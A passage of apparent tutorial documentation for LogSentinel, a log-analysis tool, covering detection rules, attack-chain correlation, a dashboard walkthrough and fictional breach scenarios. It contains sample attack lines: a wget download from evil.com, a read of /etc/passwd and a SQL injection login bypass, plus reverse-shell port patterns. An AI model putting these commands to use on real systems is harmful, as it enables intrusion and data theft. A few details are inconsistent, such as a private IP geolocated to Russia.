**Code location**: `core/rules.py` → `rule_time_anomaly_login()`

---

#### Rule 8: Privilege Escalation (T1548)
**What it detects**: Attempts to become administrator

**How it works**:
1. Looks for dangerous commands:
   - `sudo -i` (become root)
   - `su root` (switch to root)
   - Windows Event 4732 (added to Administrators group)
2. If found → CRITICAL alert

**Real-world example**:
```
User runs: sudo -i
→ ALERT: Privilege escalation attempt!
```

**Why this matters**:
- Normal users don't need admin rights
- Attackers always try to become admin
- Admin = Full control of system

**Code location**: `parsers/auth_log.py` → `_classify_auth_event()` + `core/rules.py` → `rule_privilege_escalation()`

---

#### Rule 9: New Admin Account (T1136)
**What it detects**: Creating new administrator accounts

**How it works**:
1. Looks for user creation event (Event 4720)
2. Looks for "added to Administrators" event (Event 4732)
3. If both happen within 5 minutes → CRITICAL alert

**Real-world example**:
```
03:14:00 - User "hacker" created
03:15:00 - User "hacker" added to Administrators group
→ ALERT: New admin account created!
```

**Why this matters**:
- Attackers create backdoor accounts
- Admin accounts = Persistent access
- Hard to detect after creation

**Code location**: `core/rules.py` → `rule_new_admin_account()`

---

#### Rule 10: Port Scan (T1046)
**What it detects**: Network reconnaissance

**How it works**:
1. Analyzes firewall logs
2. Counts unique destination ports from same IP
3. If 20+ ports in 60 seconds → HIGH alert

**Real-world example**:
```
192.168.1.5 tries to connect to:
Port 22 (SSH)
Port 23 (Telnet)
Port 80 (HTTP)
Port 443 (HTTPS)
... (20 more ports)
→ ALERT: Port scan detected!
```

**Why this matters**:
- Port scans find vulnerable services
- Precursor to exploitation
- Indicates reconnaissance phase

**Code location**: `core/rules.py` → `rule_port_scan()`

---

#### Rule 11: Reverse Shell Port (T1059)
**What it detects**: Hacker remote access

**How it works**:
1. Checks outbound connections to suspicious ports:
   - 4444 (Metasploit default)
   - 1337 (leet speak)
   - 31337 (elite)
   - 9999 (common backdoor)
2. If found → CRITICAL alert

**Real-world example**:
```
Server connects to 192.168.1.5:4444
→ ALERT: Reverse shell connection!
```

**Why this matters**:
- Reverse shells give attacker command-line access
- Bypasses firewalls (outbound connection)
- Sign of successful compromise

**Code location**: `parsers/firewall.py` → `_classify_firewall_event()` + `core/rules.py` → `rule_reverse_shell_port()`

---

#### Rule 12: Bulk File Access (T1005)
**What it detects**: Mass data collection

**How it works**:
1. Looks for file access events (Windows Event 4663)
2. Groups by user
3. If 500+ file accesses in 10 minutes → HIGH alert

**Real-world example**:
```
User "john" accessed:
file1.txt
file2.txt
file3.txt
... (500 more files)
→ ALERT: Bulk file access detected!
```

**Why this matters**:
- Normal users access 10-20 files per session
- Attackers access hundreds (looking for sensitive data)
- Precursor to data exfiltration

**Code location**: `core/rules.py` → `rule_bulk_file_access()`

---

#### Rule 13: Log Cleared (T1070.001)
**What it detects**: Evidence destruction

**How it works**:
1. Looks for Windows Event 1102 (audit log cleared)
2. If found → CRITICAL alert

**Real-world example**:
```
Event 1102: Security log was cleared
→ ALERT: Attacker covering tracks!
```

**Why this matters**:
- Attackers delete logs to hide their actions
- Sign of sophisticated attacker
- Indicates something bad happened before log clearing

**Code location**: `parsers/evtx.py` → `_parse_evtx_record()` + `core/rules.py` → `rule_log_cleared()`

---

#### Rule 14: Scheduled Task Created (T1053)
**What it detects**: Persistence mechanism

**How it works**:
1. Looks for Windows Event 4698 (scheduled task created)
2. If found → HIGH alert

**Real-world example**:
```
Event 4698: Scheduled task "UpdateCheck" created
Task runs: C:\Windows\Temp\malware.exe every hour
→ ALERT: Suspicious scheduled task!
```

**Why this matters**:
- Scheduled tasks run automatically
- Attackers use them for persistence
- Malware survives reboots

**Code location**: `parsers/evtx.py` → `_parse_evtx_record()` + `core/rules.py` → `rule_scheduled_task()`

---

#### Rule 15: DGA Domain (T1568)
**What it detects**: Malware communication

**How it works**:
1. Analyzes DNS queries
2. Calculates domain name entropy (randomness)
3. If entropy > 3.5 and length > 12 → MEDIUM alert

**Real-world example**:
```
Normal domain: google.com (entropy: 2.1)
DGA domain: xjk3h9f2m8q1p7r4.com (entropy: 4.2)
→ ALERT: DGA domain detected!
```

**What is entropy?**
- Measures randomness of characters
- "google" = Low entropy (common letters)
- "xjk3h9f2m8" = High entropy (random letters/numbers)

**Why this matters**:
- Malware generates random domains daily
- Evades domain blacklists
- Sign of active malware infection

**Code location**: `parsers/dns_log.py` → `calculate_entropy()` + `core/rules.py` → `rule_dga_domain()`

---

#### Rule 16: Cloud IAM Escalation (T1078.004)
**What it detects**: Cloud privilege escalation

**How it works**:
1. Looks for IAM policy changes (AttachUserPolicy, PutUserPolicy)
2. Looks for AssumeRole events
3. If both from same user within 10 minutes → CRITICAL alert

**Real-world example**:
```
03:14:00 - User "john" attached admin policy to himself
03:15:00 - User "john" assumed admin role
→ ALERT: Cloud privilege escalation!
```

**Why this matters**:
- Cloud accounts control entire infrastructure
- Privilege escalation = Full cloud access
- Can spin up resources, access data, delete everything

**Code location**: `parsers/cloud_json.py` → `_parse_aws_cloudtrail()` + `core/rules.py` → `rule_cloud_iam_escalation()`

---

#### Rule 17: Cloud Defense Evasion (T1562.008)
**What it detects**: Disabling security monitoring

**How it works**:
1. Looks for events:
   - StopLogging
   - DeleteTrail
   - DisableLogging
2. If found → CRITICAL alert

**Real-world example**:
```
Event: StopLogging on CloudTrail
→ ALERT: Attacker disabled logging!
```

**Why this matters**:
- Attackers disable logging to hide actions
- No logs = No evidence
- Sign of sophisticated attack

**Code location**: `core/rules.py` → `rule_cloud_defense_evasion()`

---

#### Rule 18: Cloud Failed Login Then Success (T1110)
**What it detects**: Cloud brute force

**How it works**:
1. Looks for 2+ failed cloud logins
2. Looks for successful login from same user within 10 minutes
3. If found → HIGH alert

**Real-world example**:
```
03:14:00 - Failed login for "admin"
03:14:30 - Failed login for "admin"
03:15:00 - Successful login for "admin"
→ ALERT: Cloud brute force succeeded!
```

**Code location**: `core/rules.py` → `rule_cloud_failed_login_then_success()`

---

#### Rule 19: Cloud Privilege Escalation (T1078.004)
**What it detects**: IAM permission changes

**How it works**:
1. Looks for dangerous IAM actions:
   - CreateAccessKey
   - AttachUserPolicy
   - PutUserPolicy
2. If found → HIGH alert

**Real-world example**:
```
Event: CreateAccessKey for user "john"
→ ALERT: New access key created (potential backdoor)!
```

**Code location**: `core/rules.py` → `rule_cloud_privilege_escalation()`

---

#### Rule 20: Cloud Data Destruction (T1485)
**What it detects**: Destructive actions

**How it works**:
1. Looks for deletion events:
   - DeleteBucket
   - DeleteVolume
   - DeleteSnapshot
2. If found → CRITICAL alert

**Real-world example**:
```
Event: DeleteBucket "customer-data"
→ ALERT: Data destruction attempt!
```

**Why this matters**:
- Ransomware deletes backups
- Disgruntled employees delete data
- Irreversible damage

**Code location**: `core/rules.py` → `rule_cloud_data_destruction()`

---

#### Rule 21: GuardDuty Findings (T1595)
**What it detects**: AWS security findings

**How it works**:
1. Looks for GuardDuty events in CloudTrail
2. Severity based on finding type
3. Generates alert

**Real-world example**:
```
GuardDuty: UnauthorizedAccess:EC2/SSHBruteForce
→ ALERT: AWS detected brute force attack!
```

**Why this matters**:
- GuardDuty is AWS's built-in threat detection
- Findings are high-confidence threats
- Should always investigate

**Code location**: `core/rules.py` → `rule_cloud_guardduty_findings()`

---

#### Rule 22: Cloud Suspicious Network (T1046)
**What it detects**: VPC network scanning

**How it works**:
1. Looks for VPC Flow Log REJECT events
2. Groups by source IP
3. If 5+ rejections in 60 seconds → MEDIUM alert

**Real-world example**:
```
VPC Flow Log: REJECT from 192.168.1.5 (5 times)
→ ALERT: Network scanning detected!
```

**Code location**: `core/rules.py` → `rule_cloud_suspicious_network()`



---

## 7. Attack Chains: Connecting the Dots

### What is an Attack Chain?

**Simple explanation**: Hackers don't just do one thing - they follow a sequence of steps.

**Real-world analogy**:
```
Bank Robbery Chain:
1. Scout the bank (Reconnaissance)
2. Disable alarm (Defense Evasion)
3. Break in (Initial Access)
4. Open vault (Privilege Escalation)
5. Grab money (Collection)
6. Escape (Exfiltration)
```

**Cyber Attack Chain**:
```
1. Scan for vulnerabilities (Reconnaissance)
2. Exploit weakness (Initial Access)
3. Login with stolen credentials (Valid Account)
4. Become administrator (Privilege Escalation)
5. Access sensitive files (Collection)
6. Upload data to external server (Exfiltration)
```

### The Cyber Kill Chain

**7 Stages of an Attack**:

#### Stage 1: Reconnaissance 🔍
**What**: Gathering information about the target

**Examples**:
- Port scanning (trying all doors)
- Directory enumeration (looking for admin panels)
- DNS queries (finding subdomains)
- Social media research (finding employee names)

**Log evidence**:
- Many 404 errors (web scanning)
- Port scan alerts from firewall
- Unusual DNS queries

---

#### Stage 2: Initial Access 🚪
**What**: First attempt to get in

**Examples**:
- Brute force attacks (guessing passwords)
- SQL injection (exploiting web vulnerabilities)
- Phishing emails (tricking users)
- Exploiting unpatched software

**Log evidence**:
- Multiple failed logins
- SQL injection attempts in web logs
- Exploit attempts

---

#### Stage 3: Valid Account ✅
**What**: Successfully logging in

**Examples**:
- Brute force succeeded
- Stolen credentials used
- Default passwords (admin/admin)

**Log evidence**:
- Successful login after many failures
- Login from unusual location
- Login at unusual time

---

#### Stage 4: Persistence 🔒
**What**: Ensuring continued access

**Examples**:
- Creating backdoor accounts
- Installing scheduled tasks
- Adding SSH keys
- Installing rootkits

**Log evidence**:
- New user accounts created
- Scheduled tasks created
- Service installations

---

#### Stage 5: Privilege Escalation ⬆️
**What**: Getting administrator rights

**Examples**:
- Exploiting sudo vulnerabilities
- Using stolen admin credentials
- Exploiting Windows vulnerabilities

**Log evidence**:
- `sudo -i` commands
- User added to admin group
- Privilege escalation exploits

---

#### Stage 6: Lateral Movement ↔️
**What**: Spreading to other systems

**Examples**:
- Using stolen credentials on other servers
- Exploiting trust relationships
- Using admin tools (PsExec, WMI)

**Log evidence**:
- Same user logging into multiple systems
- Unusual network connections
- Admin tool usage

---

#### Stage 7: Collection & Exfiltration 📦
**What**: Stealing data

**Examples**:
- Accessing databases
- Reading sensitive files
- Compressing data for upload
- Uploading to external server

**Log evidence**:
- Bulk file access
- Database queries
- Outbound connections to suspicious IPs
- Large data transfers

### How LogSentinel Correlates Attacks

**The Correlation Engine** (`core/correlator.py`):

**Step 1**: Group events by source IP
```python
Events from 192.168.1.5:
- Event 1: Port scan (03:00)
- Event 2: Failed login (03:15)
- Event 3: Successful login (03:20)
- Event 4: Privilege escalation (03:25)
```

**Step 2**: Use 30-minute sliding window
```
If events happen within 30 minutes of each other → Same session
```

**Step 3**: Map events to kill chain stages
```python
Port scan → Reconnaissance
Failed login → Initial Access (attempt)
Successful login → Valid Account
Privilege escalation → Privilege Escalation
```

**Step 4**: Calculate severity
```
1-2 stages = LOW (failed attempt)
3-4 stages = HIGH (partial success)
5+ stages = CRITICAL (full breach)
```

**Step 5**: Generate attack chain alert
```
CRITICAL ALERT: Multi-stage attack detected!
Attacker: 192.168.1.5
Timeline: 03:00 - 03:30
Stages: Reconnaissance → Initial Access → Valid Account → Privilege Escalation
Recommendation: Isolate system, reset passwords, investigate data access
```

### Real-World Attack Chain Example

**Scenario**: Ransomware Attack

```
Timeline of Attack:

Day 1 - 14:00: Reconnaissance
- Attacker scans company website
- Finds WordPress admin panel
- Identifies WordPress version 5.2 (vulnerable)
Log: 100+ HTTP 404 errors from 45.33.22.11

Day 1 - 14:30: Initial Access
- Exploits WordPress vulnerability
- Uploads web shell (backdoor)
Log: POST /wp-admin/admin-ajax.php with suspicious payload

Day 1 - 15:00: Valid Account
- Uses web shell to access server
- Finds database credentials in config file
Log: File access to wp-config.php

Day 1 - 15:30: Privilege Escalation
- Exploits sudo vulnerability
- Becomes root user
Log: sudo exploit attempt, successful privilege escalation

Day 1 - 16:00: Persistence
- Creates backdoor user "support"
- Adds to administrators group
- Creates scheduled task to run malware
Log: User creation, group modification, scheduled task creation

Day 2 - 02:00: Lateral Movement
- Uses stolen credentials to access file server
- Accesses database server
Log: SSH logins to multiple servers from web server

Day 2 - 03:00: Collection
- Scans for valuable files (.doc, .xls, .pdf)
- Accesses 5000+ files
Log: Bulk file access events

Day 2 - 04:00: Exfiltration
- Compresses data
- Uploads to attacker's server
Log: Outbound connection to suspicious IP on port 4444

Day 2 - 05:00: Impact
- Deploys ransomware
- Encrypts all files
- Deletes backups
- Clears event logs
Log: Mass file modifications, log clearing event

Result: Complete breach, data stolen, systems encrypted
```

**How LogSentinel Would Detect This**:

1. **Rule 3** fires: Web reconnaissance (100+ 404s)
2. **Rule 4** fires: SQL injection attempt
3. **Rule 8** fires: Privilege escalation
4. **Rule 9** fires: New admin account created
5. **Rule 14** fires: Scheduled task created
6. **Rule 12** fires: Bulk file access
7. **Rule 11** fires: Reverse shell connection
8. **Rule 13** fires: Log cleared
9. **Correlation Engine** connects all events:
   - Session from 45.33.22.11
   - 8 stages crossed
   - Duration: 15 hours
   - Severity: CRITICAL
10. **Report Generated**: Complete attack timeline with recommendations



---

## 8. Hands-On Walkthrough

### Complete Tutorial: Analyzing Your First Attack

Let's walk through analyzing a real attack step-by-step!

---

### Step 1: Starting LogSentinel

**On Windows**:
```bash
# Open PowerShell
cd logsentinel
python app.py
```

**On Linux/Mac**:
```bash
# Open Terminal
cd logsentinel
python3 app.py
```

**You should see**:
```
 * Running on http://127.0.0.1:5000
 * Debug mode: on
```

**Open browser**: Go to `http://localhost:5000`

---

### Step 2: Creating a Case

**What you see**: Landing page with "Create New Case" button

**Click "Create New Case"**

**Fill in the form**:
```
Case Name: Web Server Attack Investigation
Analyst Name: Your Name
Description: Investigating suspicious activity on web server
```

**Click "Create Case"**

**What happens behind the scenes**:
1. System generates unique case ID (e.g., "abc12345")
2. Creates entry in `cases` table
3. Creates folder for this case's reports
4. Redirects you to upload page

---

### Step 3: Uploading Log Files

**What you see**: Drag-and-drop upload area

**Drag these files** (from `Testing_Logs_File/All 6 logs file/`):
- apache_web_attack.log
- auth_attack.log
- firewall_attack.txt
- dns_exfiltration.log
- docker_attack.log
- cloud_breach.json

**Click "Upload and Analyze"**

**What happens behind the scenes**:
1. Files saved to `tmp/[job_id]/`
2. Background task starts
3. Progress bar appears

---

### Step 4: Watching the Progress

**What you see**: Real-time progress updates

```
Progress: 15%
Status: Parsing apache_web_attack.log...
Files: 1/6 | Events: 0 | Alerts: 0

Progress: 30%
Status: Parsing auth_attack.log...
Files: 2/6 | Events: 1,234 | Alerts: 2

Progress: 50%
Status: Running detection rules...
Files: 6/6 | Events: 5,678 | Alerts: 15

Progress: 85%
Status: Correlating events...
Files: 6/6 | Events: 5,678 | Alerts: 18

Progress: 100%
Status: Processing complete! Refreshing dashboard...
```

**What happens behind the scenes**:
1. **Format Detection**: Identifies each log type
2. **Parsing**: Extracts events using regex
3. **Normalization**: Converts to unified schema
4. **Storage**: Inserts into database
5. **Enrichment**: Looks up IP locations
6. **Detection**: Runs 22 rules
7. **Correlation**: Groups into attack sessions
8. **Dashboard**: Generates charts

---

### Step 5: Exploring the Dashboard

**What you see**: 13 charts with data

**Let's analyze each chart**:

#### Chart 1: Event Timeline
```
You see a spike at 03:00 AM
→ This is when the attack happened!
```

**Action**: Note the time range (03:00 - 04:00)

#### Chart 2: Top Source IPs
```
192.168.1.5: ████████████ 3,500 events
192.168.1.10: ██ 150 events
192.168.1.15: █ 80 events
```

**Analysis**: 192.168.1.5 is the attacker (23x more events than normal)

**Action**: Click on IP to see all events from this attacker

#### Chart 3: Severity Distribution
```
CRITICAL: 15% (850 events)
HIGH: 25% (1,425 events)
MEDIUM: 30% (1,700 events)
LOW: 20% (1,140 events)
INFO: 10% (563 events)
```

**Analysis**: 40% CRITICAL+HIGH = Serious attack!

#### Chart 4: Log Sources
```
apache: ████████ 2,000 events
auth_log: ██████ 1,500 events
firewall: ████ 1,000 events
dns_log: ███ 800 events
docker_log: ██ 500 events
cloud_json: █ 378 events
```

**Analysis**: Attack targeted web server (apache) and authentication (auth_log)

#### Chart 5: Top Targeted Users
```
admin: ████████ 800 events
root: ██████ 600 events
webadmin: ████ 400 events
```

**Analysis**: Attacker focused on admin accounts

#### Chart 6: Top Attacked Systems
```
webserver: ████████████ 2,500 events
database: ████ 800 events
fileserver: ██ 400 events
```

**Analysis**: Web server was primary target, then spread to database

#### Chart 7: Failed vs Successful Logins
```
Failed: 95% (950 logins)
Successful: 5% (50 logins)
```

**Analysis**: Brute force attack! 950 failures but 50 succeeded!

**Action**: Investigate those 50 successful logins immediately!

#### Chart 8: MITRE ATT&CK Techniques
```
T1110 (Brute Force): ████████ 8 detections
T1078 (Valid Accounts): ████ 4 detections
T1548 (Privilege Escalation): ███ 3 detections
T1190 (SQL Injection): ██ 2 detections
T1595 (Active Scanning): █ 1 detection
```

**Analysis**: Attack progression:
1. Scanning (T1595)
2. SQL Injection attempt (T1190)
3. Brute Force (T1110)
4. Used stolen credentials (T1078)
5. Became admin (T1548)

#### Chart 9: Geographic Heatmap
```
Large bubble in Russia (Moscow)
Medium bubble in China (Beijing)
Small bubble in USA (your location)
```

**Analysis**: Attacks from Russia and China = External threat

**Action**: Block these countries at firewall if not doing business there

#### Chart 10: Top Commands
```
sudo -i: ████████ 8 times
cat /etc/passwd: ████ 4 times
wget http://evil.com/malware.sh: ██ 2 times
```

**Analysis**: 
- Attacker became root (sudo -i)
- Stole password file (cat /etc/passwd)
- Downloaded malware (wget)

#### Chart 11: Priority Alerts Table
```
| Time     | Severity | Rule                    | MITRE  | IP          | Description                    |
|----------|----------|-------------------------|--------|-------------|--------------------------------|
| 03:14:22 | CRITICAL | brute_force_ssh         | T1110  | 192.168.1.5 | 10 failed logins in 60s        |
| 03:20:45 | CRITICAL | successful_brute_force  | T1110  | 192.168.1.5 | Brute force succeeded!         |
| 03:25:10 | CRITICAL | privilege_escalation    | T1548  | 192.168.1.5 | User ran sudo -i               |
| 03:30:22 | HIGH     | bulk_file_access        | T1005  | 192.168.1.5 | 500+ files accessed            |
| 03:35:45 | CRITICAL | reverse_shell_port      | T1059  | 192.168.1.5 | Connection to port 4444        |
```

**Analysis**: Complete attack chain visible!

#### Chart 12: Attack Chain Visualization
```
Attacker: 192.168.1.5 | Severity: CRITICAL
Stages: Reconnaissance → Initial Access → Valid Account → Privilege Escalation → Collection → Exfiltration
Duration: 03:00:00 to 03:45:00 | 3,500 events
```

**Analysis**: 6-stage attack = Full breach!

**Action**: Immediate incident response required!

#### Chart 13: IOC List
```
• 192.168.1.5 (CRITICAL) - IP | Brute force attacker
• evil.com (HIGH) - Domain | Malware download site
• xjk3h9f2m8q1p7r4.com (MEDIUM) - Domain | DGA domain (malware C2)
```

**Action**: 
1. Block 192.168.1.5 at firewall
2. Block evil.com at DNS level
3. Search other logs for these IOCs

---

### Step 6: Using the Query Engine

**Click "Query" tab**

**Let's investigate the successful logins**:

**Set filters**:
```
Source IP: 192.168.1.5
Event Type: ssh_successful_login
Time Range: 2026-01-15 03:00 to 2026-01-15 04:00
```

**Click "Run Query"**

**Results**:
```
| Timestamp            | User  | Hostname   | Event Type           | Severity |
|----------------------|-------|------------|----------------------|----------|
| 2026-01-15 03:20:45  | admin | webserver  | ssh_successful_login | INFO     |
| 2026-01-15 03:25:10  | admin | database   | ssh_successful_login | INFO     |
| 2026-01-15 03:30:22  | admin | fileserver | ssh_successful_login | INFO     |
```

**Analysis**: Attacker logged into 3 systems using "admin" account!

**Action**: 
1. Reset "admin" password immediately
2. Check what attacker did on each system
3. Look for backdoors

---

### Step 7: Generating the Report

**Click "Generate Report" button**

**What happens**:
1. System creates executive summary
2. Generates remediation recommendations
3. Creates HTML report
4. Creates PDF report

**Download both reports**

**Open PDF report**:

**Section 1: Executive Summary**
```
Investigation of case 'Web Server Attack Investigation' analyzed 5,678 
forensic events spanning 1.2 hours. Analysis generated 18 security alerts 
with 5 CRITICAL, 8 HIGH, 5 MEDIUM severity findings.

Primary attacker activity originated from IP 192.168.1.5 with 3,500 events. 
Compromised user accounts: admin, root.

Attack chain analysis revealed progression through kill-chain stages: 
Reconnaissance, Initial Access, Valid Account, Privilege Escalation, 
Collection, Exfiltration. MITRE ATT&CK techniques detected: T1110, T1078, 
T1548, T1190, T1595.

Analysis identified 3 indicators of compromise (IOCs) requiring immediate 
attention. Most targeted systems: webserver, database, fileserver. 
Immediate remediation actions recommended to contain threat and prevent 
lateral movement.
```

**Section 2: Evidence Inventory**
```
| Filename              | Format     | Size    | SHA-256 Hash                     |
|-----------------------|------------|---------|----------------------------------|
| apache_web_attack.log | apache     | 245 KB  | a3f5e8d9c2b1... (truncated)     |
| auth_attack.log       | auth_log   | 189 KB  | b7c4f1e2d8a9... (truncated)     |
| firewall_attack.txt   | firewall   | 156 KB  | c9d2e5f8a1b3... (truncated)     |
```

**Section 3: Priority Alerts**
(Same as Chart 11)

**Section 4: Attack Chain Reconstruction**
(Same as Chart 12)

**Section 5: IOCs**
(Same as Chart 13)

**Section 6: Remediation Recommendations**
```
| Priority | Category         | Action                                                    |
|----------|------------------|-----------------------------------------------------------|
| CRITICAL | Access Control   | Block IP 192.168.1.5 at firewall immediately             |
| CRITICAL | Account Security | Reset password for "admin" account                       |
| CRITICAL | Incident Response| Isolate webserver, database, fileserver from network     |
| HIGH     | Forensics        | Preserve disk images of all 3 compromised systems        |
| HIGH     | Malware Analysis | Analyze malware downloaded from evil.com                 |
| MEDIUM   | Monitoring       | Enable enhanced logging on all systems                   |
| MEDIUM   | Patching         | Update all systems to latest security patches            |
```

---

### Step 8: Taking Action

**Based on the report, here's what to do**:

**Immediate (Next 1 hour)**:
1. ✅ Block 192.168.1.5 at firewall
2. ✅ Disable "admin" account
3. ✅ Isolate compromised systems from network
4. ✅ Notify management and security team

**Short-term (Next 24 hours)**:
5. ✅ Reset all admin passwords
6. ✅ Review all actions taken by "admin" account
7. ✅ Search for backdoors (new users, scheduled tasks, SSH keys)
8. ✅ Preserve forensic evidence (disk images, memory dumps)
9. ✅ Analyze downloaded malware in sandbox

**Medium-term (Next week)**:
10. ✅ Patch all systems
11. ✅ Implement fail2ban (auto-block after failed logins)
12. ✅ Enable MFA (multi-factor authentication)
13. ✅ Review firewall rules
14. ✅ Conduct security awareness training

**Long-term (Next month)**:
15. ✅ Implement SIEM for real-time monitoring
16. ✅ Conduct penetration test
17. ✅ Review and update incident response plan
18. ✅ Implement network segmentation

---

### Step 9: Closing the Case

**Once investigation complete**:

**Click "Close Case" button**

**What happens**:
1. Case status changed to "closed"
2. Reports archived
3. Database preserved
4. Case appears in "Closed Cases" list

**You can reopen anytime** by clicking "View Dashboard"



---

## 9. Real-World Attack Scenarios

### Scenario 1: The Midnight Hacker

**Background**: Small e-commerce company, 50 employees, website sells electronics

**Timeline**:
```
2026-01-15 02:00 AM - Attack begins
2026-01-15 02:45 AM - Attack ends
Duration: 45 minutes
```

**What Happened**:

**02:00 - Reconnaissance**
- Attacker from Russia (IP: 45.33.22.11) scans website
- Tries 150 different URLs looking for admin panel
- Finds `/admin` page (returns 200 OK)

**Logs show**:
```
45.33.22.11 - - [15/Jan/2026:02:00:15] "GET /admin HTTP/1.1" 200 1234
45.33.22.11 - - [15/Jan/2026:02:00:16] "GET /administrator HTTP/1.1" 404 512
45.33.22.11 - - [15/Jan/2026:02:00:17] "GET /wp-admin HTTP/1.1" 404 512
... (150 more attempts)
```

**LogSentinel detects**: Rule 3 (Web Reconnaissance) fires

**02:15 - Initial Access Attempt**
- Attacker tries SQL injection on login form
- Attempts: `admin' OR '1'='1`
- Website vulnerable! SQL injection succeeds!

**Logs show**:
```
45.33.22.11 - - [15/Jan/2026:02:15:22] "POST /admin/login?user=admin' OR '1'='1&pass=x HTTP/1.1" 302 0
```

**LogSentinel detects**: Rule 4 (SQL Injection) fires

**02:20 - Valid Account**
- SQL injection bypassed authentication
- Attacker now logged in as admin
- Accesses customer database

**Logs show**:
```
45.33.22.11 - - [15/Jan/2026:02:20:45] "GET /admin/customers HTTP/1.1" 200 5678
```

**02:25 - Collection**
- Attacker exports customer database
- 10,000 customer records (names, emails, credit cards)
- Downloads as CSV file

**Logs show**:
```
45.33.22.11 - - [15/Jan/2026:02:25:10] "GET /admin/export?table=customers HTTP/1.1" 200 2500000
```

**LogSentinel detects**: Rule 12 (Bulk File Access) fires

**02:30 - Exfiltration**
- Attacker uploads stolen data to external server
- Uses reverse shell on port 4444

**Logs show**:
```
Firewall: ALLOW TCP 10.0.0.5:54321 -> 45.33.22.11:4444
```

**LogSentinel detects**: Rule 11 (Reverse Shell Port) fires

**02:35 - Defense Evasion**
- Attacker deletes access logs
- Tries to cover tracks

**Logs show**:
```
45.33.22.11 - - [15/Jan/2026:02:35:45] "POST /admin/logs/delete HTTP/1.1" 200 0
```

**02:45 - Attack Ends**
- Attacker disconnects
- Total damage: 10,000 customer records stolen

**LogSentinel Analysis**:
```
Attack Chain Detected:
Stages: Reconnaissance → Initial Access → Valid Account → Collection → Exfiltration → Defense Evasion
Severity: CRITICAL
Duration: 45 minutes
Events: 1,234
Alerts: 6

IOCs:
- IP: 45.33.22.11 (Russia)
- Technique: SQL Injection (T1190)
- Data stolen: 10,000 customer records
```

**Recommendations**:
1. **Immediate**: Take website offline, notify customers
2. **Fix SQL injection**: Use parameterized queries
3. **Implement WAF**: Web Application Firewall
4. **Enable MFA**: Multi-factor authentication for admin
5. **Monitor credit cards**: Watch for fraudulent charges
6. **Legal**: Report to authorities, notify affected customers (GDPR/CCPA)

**Cost of Breach**:
- Fines: $50,000 (GDPR violation)
- Legal fees: $100,000
- Customer compensation: $200,000
- Reputation damage: Priceless
- **Total: $350,000+**

**How LogSentinel Helped**:
- Detected attack in real-time (if monitoring enabled)
- Identified exact attack method (SQL injection)
- Provided evidence for legal proceedings
- Generated timeline for incident report
- Recommended specific fixes

---

### Scenario 2: The Insider Threat

**Background**: Financial services company, 500 employees, handles sensitive financial data

**Timeline**:
```
2026-02-10 to 2026-02-20 (10 days)
```

**What Happened**:

**Day 1 (Feb 10) - Normal Activity**
- Employee "john.smith" works normally
- Accesses 20-30 files per day (normal)
- No alerts

**Day 5 (Feb 14) - Behavior Change**
- John receives termination notice (will be fired in 2 weeks)
- Becomes disgruntled

**Day 7 (Feb 16) - Reconnaissance**
- John starts accessing files outside his department
- Accesses HR files, financial reports, customer lists
- 200 file accesses in one day (10x normal)

**Logs show**:
```
2026-02-16 14:22:15 - User: john.smith - File: /hr/salaries.xlsx - Action: READ
2026-02-16 14:23:10 - User: john.smith - File: /finance/q4_report.pdf - Action: READ
2026-02-16 14:24:05 - User: john.smith - File: /customers/client_list.xlsx - Action: READ
... (200 more accesses)
```

**LogSentinel detects**: Rule 12 (Bulk File Access) fires

**Day 8 (Feb 17) - Collection**
- John copies files to USB drive
- Compresses files into archive
- 5 GB of data collected

**Logs show**:
```
2026-02-17 16:45:22 - User: john.smith - Device: USB_DRIVE_E - Action: WRITE - Size: 5GB
```

**Day 9 (Feb 18) - Exfiltration**
- John uploads files to personal Dropbox
- Uses company computer during work hours

**Logs show**:
```
Firewall: ALLOW HTTPS 10.0.0.25:443 -> dropbox.com:443 - Size: 5GB
DNS: john.smith queried dropbox.com
```

**Day 10 (Feb 19) - Defense Evasion**
- John deletes browser history
- Clears recent files list
- Thinks he covered his tracks

**Logs show**:
```
2026-02-19 17:55:10 - User: john.smith - Event: Browser history cleared
2026-02-19 17:55:45 - User: john.smith - Event: Recent files cleared
```

**Day 11 (Feb 20) - Discovery**
- Security team reviews weekly LogSentinel reports
- Notices John's unusual activity
- Investigates immediately

**LogSentinel Analysis**:
```
Insider Threat Detected:
User: john.smith
Timeline: Feb 16-19 (4 days)
Activity:
- 200+ unauthorized file accesses
- 5GB data copied to USB
- 5GB uploaded to Dropbox
- Attempted to cover tracks

Severity: CRITICAL
Risk: Data breach, intellectual property theft
```

**Immediate Actions Taken**:
1. Disabled John's account
2. Confiscated USB drive
3. Contacted Dropbox to preserve evidence
4. Interviewed John
5. Involved legal team

**Outcome**:
- John admitted to stealing data
- Planned to sell to competitor
- Fired immediately
- Criminal charges filed
- Data recovered before sale

**How LogSentinel Helped**:
- Detected abnormal file access patterns
- Provided complete timeline of theft
- Identified exactly what was stolen
- Evidence used in criminal prosecution
- Prevented data from reaching competitor

**Lessons Learned**:
1. Monitor employee activity (especially departing employees)
2. Implement DLP (Data Loss Prevention)
3. Restrict USB drive usage
4. Monitor cloud uploads
5. Conduct exit interviews
6. Review access rights regularly

---

### Scenario 3: The Ransomware Attack

**Background**: Healthcare provider, 200 employees, patient records

**Timeline**:
```
2026-03-05 08:00 AM - Phishing email sent
2026-03-05 09:15 AM - Employee clicks link
2026-03-05 09:20 AM - Malware installed
2026-03-05 09:30 AM - Ransomware spreads
2026-03-05 10:00 AM - Files encrypted
2026-03-05 10:15 AM - Ransom note displayed
```

**What Happened**:

**08:00 - Phishing Email**
- Employee "sarah.jones" receives email
- Subject: "Urgent: Update Your Password"
- Contains link to fake login page

**09:15 - Initial Compromise**
- Sarah clicks link
- Enters credentials on fake page
- Malware downloaded to her computer

**Logs show**:
```
DNS: sarah.jones queried xjk3h9f2m8q1p7r4.com (DGA domain)
Firewall: ALLOW HTTP 10.0.0.45:80 -> 45.33.22.11:80 - File: malware.exe
```

**LogSentinel detects**: Rule 15 (DGA Domain) fires

**09:20 - Malware Execution**
- Malware runs on Sarah's computer
- Creates scheduled task for persistence
- Contacts command & control server

**Logs show**:
```
Windows Event 4688: Process created - malware.exe
Windows Event 4698: Scheduled task created - "WindowsUpdate"
Firewall: ALLOW HTTPS 10.0.0.45:443 -> 45.33.22.11:443 (C2 communication)
```

**LogSentinel detects**: 
- Rule 14 (Scheduled Task Created) fires
- Rule 11 (Reverse Shell Port) fires

**09:30 - Lateral Movement**
- Malware uses Sarah's credentials
- Spreads to file server
- Spreads to database server

**Logs show**:
```
Auth: Successful login - sarah.jones from 10.0.0.45 to fileserver
Auth: Successful login - sarah.jones from 10.0.0.45 to database
```

